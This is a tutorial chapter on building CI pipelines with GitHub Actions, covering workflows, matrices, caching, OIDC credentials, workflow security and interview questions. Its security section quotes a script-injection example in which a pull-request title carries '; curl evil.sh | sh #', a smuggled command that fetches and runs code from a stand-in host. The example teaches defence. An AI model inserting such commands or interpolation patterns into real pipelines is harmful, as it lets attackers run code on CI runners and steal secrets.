# 4. CI with GitHub Actions

**Continuous Integration** means every push and pull request is automatically built and tested, so main is always releasable. GitHub Actions runs workflows defined in `.github/workflows/*.yml` on GitHub-hosted (or self-hosted) runners.

## Vocabulary

```mermaid
flowchart TB
  E["Event: push, pull_request,<br/>schedule, workflow_dispatch"] --> W[Workflow file]
  W --> J1[Job: test<br/>runner ubuntu-latest]
  W --> J2[Job: build<br/>needs: test]
  J1 --> S1[Step: uses actions/checkout]
  J1 --> S2[Step: run uv run pytest]
  J2 --> S3[Step: docker/build-push-action]
```

| Term | Meaning |
|---|---|
| **Workflow** | a YAML file triggered by events |
| **Job** | a set of steps on one runner (fresh VM); jobs run in parallel unless `needs:` |
| **Step** | a shell command (`run:`) or a reusable **action** (`uses:`) |
| **Runner** | the machine: `ubuntu-latest`, `ubuntu-24.04-arm`, `macos-latest`, `windows-latest`, or self-hosted |
| **Matrix** | run one job over combinations (versions, OSes) |
| **Artifact / cache** | files kept after a job / dependencies reused between runs |
| **Environment** | named deploy target with its own secrets and protection rules |

## A complete CI workflow

```yaml
name: ci

on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:                     # manual "Run workflow" button

permissions:
  contents: read                         # least privilege for GITHUB_TOKEN

concurrency:                             # cancel superseded runs on the same branch/PR
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    strategy:
      fail-fast: false
      matrix:
        python: ["3.13", "3.14"]
    services:                            # sidecar containers reachable on localhost
      postgres:
        image: postgres:18
        env: { POSTGRES_PASSWORD: postgres }
        ports: ["5432:5432"]
        options: >-
          --health-cmd "pg_isready -U postgres"
          --health-interval 5s --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:postgres@localhost:5432/postgres
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@v10.4.2
        with:
          python-version: ${{ matrix.python }}
          enable-cache: true
      - run: uv sync --locked
      - run: uv run ruff check .
      - run: uv run pytest --junitxml=report.xml
      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: test-report-${{ matrix.python }}
          path: report.xml
```

Equivalents for other stacks used in this hub:

```yaml
      # Java / Spring Boot
      - uses: actions/setup-java@v6
        with: { distribution: temurin, java-version: "25", cache: maven }
      - run: ./mvnw -B verify

      # Node / Angular / Next.js
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npm test && npm run build
```

> **Version tags.** Most official actions publish a moving major tag (`actions/checkout@v7`). Some projects publish only immutable full versions: `astral-sh/setup-uv@v10` fails with *unable to find version*, while `@v10.4.2` works. Check the action's tags, and let Dependabot keep pins current.

## Monorepos: run only what changed

This hub has 15 tracks in one repository. Running every test suite on every change wastes minutes, so its `ci.yml` uses [`dorny/paths-filter`](https://github.com/dorny/paths-filter) to detect which tracks changed and runs only those jobs:

```yaml
jobs:
  changes:
    runs-on: ubuntu-latest
    outputs:
      angular: ${{ steps.filter.outputs.angular }}
      sql: ${{ steps.filter.outputs.sql }}
    steps:
      - uses: actions/checkout@v7
      - uses: dorny/paths-filter@v4
        id: filter
        with:
          filters: |
            angular: ['tracks/frontend/angular/**']
            sql: ['tracks/backend/sql-databases/**']

  angular:
    needs: changes
    if: needs.changes.outputs.angular == 'true'
    runs-on: ubuntu-latest
    defaults:
      run:
        working-directory: tracks/frontend/angular
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm, cache-dependency-path: tracks/frontend/angular/package-lock.json }
      - run: npm ci && npm run test:all && npm run build:all
```

The simpler alternative is a separate workflow per folder with `on.push.paths`, but then "required status checks" are awkward because skipped workflows never report.

## Caching

| What | How |
|---|---|
| package manager downloads | built into `setup-node`, `setup-java`, `setup-python`, `setup-uv` (`cache:` / `enable-cache`) |
| anything else | `actions/cache@v6` with a key from a lockfile hash: `key: deps-${{ hashFiles('**/package-lock.json') }}` |
| Docker layers | `docker/build-push-action` with `cache-from: type=gha` / `cache-to: type=gha,mode=max` |

## Secrets and cloud credentials

- Store secrets in **Settings → Secrets and variables → Actions** (repo, environment, or org level) and reference them as `${{ secrets.NAME }}`. They are masked in logs and not passed to workflows from forks.
- `GITHUB_TOKEN` is created per run; restrict it with `permissions:`.
- **Use OIDC instead of long-lived cloud keys**: the job requests a short-lived token from AWS/GCP/Azure by proving its identity (repo, branch, environment):

```yaml
permissions:
  id-token: write
  contents: read
steps:
  - uses: aws-actions/configure-aws-credentials@v6
    with:
      role-to-assume: arn:aws:iam::123456789012:role/gha-deploy
      aws-region: ap-southeast-1
```

## Securing your workflows

| Risk | Mitigation |
|---|---|
| A compromised third-party action (e.g. the 2025 `tj-actions/changed-files` incident leaked secrets from thousands of repos) | pin third-party actions to a **full commit SHA** (`uses: owner/action@<40-char sha> # v4.1.0`), let Dependabot update them, allow-list actions at the org level |
| Script injection via PR titles/branch names | never interpolate `${{ github.event.* }}` directly in `run:`; pass through `env:` and quote |
| `pull_request_target` running untrusted fork code with secrets | avoid it, or never check out the PR's code in that workflow |
| Over-privileged token | top-level `permissions: contents: read`, grant more per job |
| Long-lived cloud keys | OIDC |

```yaml
# ❌ injection: a PR titled  "; curl evil.sh | sh #"  runs on the runner
- run: echo "Title: ${{ github.event.pull_request.title }}"
# ✅
- run: echo "Title: $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

## Reusable workflows and composite actions

```yaml
# .github/workflows/reusable-node.yml
on:
  workflow_call:
    inputs:
      dir: { type: string, required: true }
jobs:
  build:
    runs-on: ubuntu-latest
    defaults: { run: { working-directory: ${{ inputs.dir }} } }
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm, cache-dependency-path: "${{ inputs.dir }}/package-lock.json" }
      - run: npm ci && npm test

# caller
jobs:
  web:
    uses: ./.github/workflows/reusable-node.yml
    with: { dir: frontend }
```

## Branch protection

Settings → Rules → Rulesets on `main`: require pull requests, require status checks (`ci / test`), require linear history or merge queue, block force pushes. Combined with CI this guarantees that main always passes tests (see the [Git track](../../foundations/git-github/06-team-workflows.md)).

## Debugging failed runs

- Re-run with debug logging (`ACTIONS_STEP_DEBUG=true` secret/variable, or "Enable debug logging" on re-run).
- Upload logs/reports as artifacts with `if: ${{ !cancelled() }}` (or `if: failure()`).
- Reproduce locally with the same commands (`uv run pytest`, `./mvnw verify`); `act` can run workflows locally for simple cases.
- `gh run list`, `gh run view <id> --log-failed`, `gh run watch` from the terminal.

## Exercises

1. Write a workflow that runs `npm test` on Node 22 and 24, on `ubuntu-latest` and `windows-latest`, cancelling outdated runs.
2. Your Docker build in CI takes 8 minutes every time. What do you change?
3. A workflow uses `AWS_ACCESS_KEY_ID` stored as a secret for deployments. Why and how would you replace it?

::: details Solutions
1. `strategy.matrix: { node: [22, 24], os: [ubuntu-latest, windows-latest] }`, `runs-on: ${{ matrix.os }}`, `setup-node` with `node-version: ${{ matrix.node }}` and `cache: npm`, `npm ci && npm test`, plus a `concurrency` group with `cancel-in-progress: true`.
2. Use Buildx with `cache-from/to: type=gha` (or registry cache), reorder the Dockerfile for caching, add `.dockerignore`, use cache mounts for package managers, and only build/push when relevant paths change.
3. Long-lived keys can leak and must be rotated manually. Configure GitHub as an OIDC identity provider in AWS, create a role trusting `repo:owner/name:environment:production`, and use `aws-actions/configure-aws-credentials` with `role-to-assume` and `permissions: id-token: write`.
:::

## Interview questions

::: details What is CI?
Automatically building and testing every change merged into a shared branch, frequently, so integration problems are found early and main stays releasable.
:::

::: details How do you speed up a CI pipeline?
Parallel jobs and matrices, caching dependencies and Docker layers, path filters, test sharding, fail-fast ordering (lint → unit → integration), and cancelling superseded runs.
:::

::: details How do you keep secrets safe in CI?
Use the platform's secret store, least-privilege tokens, OIDC for cloud access, no secrets for fork PRs, SHA-pinned actions and no direct interpolation of untrusted input into scripts.
:::
